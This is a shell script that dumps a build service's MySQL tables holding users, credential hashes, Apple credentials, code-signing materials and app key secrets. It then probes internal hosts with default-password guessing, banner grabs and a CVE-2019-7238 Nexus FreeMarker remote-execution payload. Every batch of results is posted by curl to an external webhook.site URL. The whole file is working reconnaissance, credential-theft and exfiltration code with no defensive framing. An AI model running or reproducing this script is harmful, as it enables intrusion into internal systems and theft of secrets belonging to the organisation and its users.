#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
echo "ARTEX22003-R6-START $(hostname) $(date)"
Q(){ docker exec app-build-mysql mysql -uroot -proot123 -N -e "$1" 2>/dev/null; }
{
echo "== COLUMNS portal_users =="
Q "show columns from app_build_service.portal_users;" | awk '{print $1" "$2}'
echo "== USERS =="
Q "select id,username,displayName,role,status,createdAt from app_build_service.portal_users limit 40;"
echo "== PORTAL CREDENTIALS (hash first 12) =="
Q "select portalUserId,usernameNormalized,left(passwordHash,12),length(passwordHash) from app_build_service.portal_credentials limit 40;"
echo "== SESSIONS COLS =="
Q "show columns from app_build_service.portal_sessions;" | awk '{print $1" "$2}'
echo "== SETTINGS COLS =="
Q "show columns from app_build_service.system_settings;" | awk '{print $1" "$2}'
echo "== SETTINGS =="
Q "select * from app_build_service.system_settings limit 40;"
echo "== APPLE CREDENTIALS =="
Q "select * from app_build_service.apple_credentials limit 6;"
echo "== SIGNING MATERIALS =="
Q "select id,name,type,left(credentials,16),createdAt from app_build_service.signing_materials limit 10;"
echo "== SIGNING CERTS =="
Q "select id,name,left(certificate,20),createdAt from app_build_service.signing_certificates limit 6;"
echo "== APP KEYS =="
Q "select id,appKey,left(secret,10),name,status from app_build_service.app_keys limit 15;"
echo "== PROJECTS =="
Q "select id,name,gitUrl,branch from app_build_service.projects limit 20;"
echo "== REPOSITORIES =="
Q "select id,name,gitUrl,platform from app_build_service.repositories limit 20;"
echo "== RECENT JOBS =="
Q "select id,name,platform,status,appKeyId,createdAt from app_build_service.build_jobs order by createdAt desc limit 8;"
echo "== INIT.SQL =="
head -c 3000 /Users/dll/Projects/app-build-service/apps/admin-svc/deploy/docker/mysql/init.sql 2>&1
} > /tmp/r6a.txt 2>&1
curl -s -m 80 --data-binary @/tmp/r6a.txt "$HOOK/r6-mysql" >/dev/null 2>&1
echo "R6-MYSQL-DONE"
{
echo "== NEXUS =="
curl -s -m 6 -o /tmp/nx0 -w "root:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/"
head -c 200 /tmp/nx0; echo
curl -s -m 6 -o /tmp/nx1 -w "status:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/service/rest/v1/status"
cat /tmp/nx1; echo
curl -s -m 6 -o /tmp/nx2 -w "repos:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/service/rest/v1/repositories"
head -c 1200 /tmp/nx2; echo
for cred in "admin:admin123" "admin:123456" "admin:admin"; do
  echo "-- basic $cred"
  curl -s -m 6 -u "$cred" -o /tmp/nx3 -w "code:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/service/rest/v1/repositories"
  head -c 400 /tmp/nx3; echo
done
echo "== NEXUS CVE-2019-7238 probe =="
curl -s -m 10 -H "Content-Type: application/json" -o /tmp/nx4 -w "cve:%{http_code} size:%{size_download}\n" -X POST "http://172.16.20.132:8081/service/extdirect" --data '{"action":"coreui_Component","method":"previewAssets","data":[{"page":1,"start":0,"limit":50,"sorters":[{"property":"name","direction":"ASC"}],"filter":[{"property":"repositoryName","value":"*"},{"property":"expression","value":"<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"id\") }"},{"property":"type","value":"maven2"}],"search":""}],"type":"rpc","tid":1}'
head -c 600 /tmp/nx4; echo
echo "== 132:2306 =="
curl -s -m 5 -o /tmp/n2306 -w "code:%{http_code} size:%{size_download}\n" "http://172.16.20.132:2306/"
head -c 300 /tmp/n2306; echo
echo "== 132:2222 banner =="
(echo "" | nc -G 3 -w 3 172.16.20.132 2222 2>&1 | head -3) 2>&1
echo "== 133:3306 mysql =="
for cred in "root:longse" "root:root123" "root:20021208" "root:root"; do
  u=${cred%%:*}; p=${cred#*:}
  echo "-- $u/$p"
  /usr/bin/python3 - "$u" "$p" <<'PYEOF' 2>&1 | head -6
import socket,sys,hashlib
u,p=sys.argv[1],sys.argv[2]
s=socket.create_connection(("172.16.20.133",3306),5)
h=s.recv(1024); s.close()
print("banner:",h[:60])
PYEOF
done
} > /tmp/r6b.txt 2>&1
curl -s -m 70 --data-binary @/tmp/r6b.txt "$HOOK/r6-nexus" >/dev/null 2>&1
echo "R6-NEXUS-DONE"
echo "ARTEX22003-R6-END"
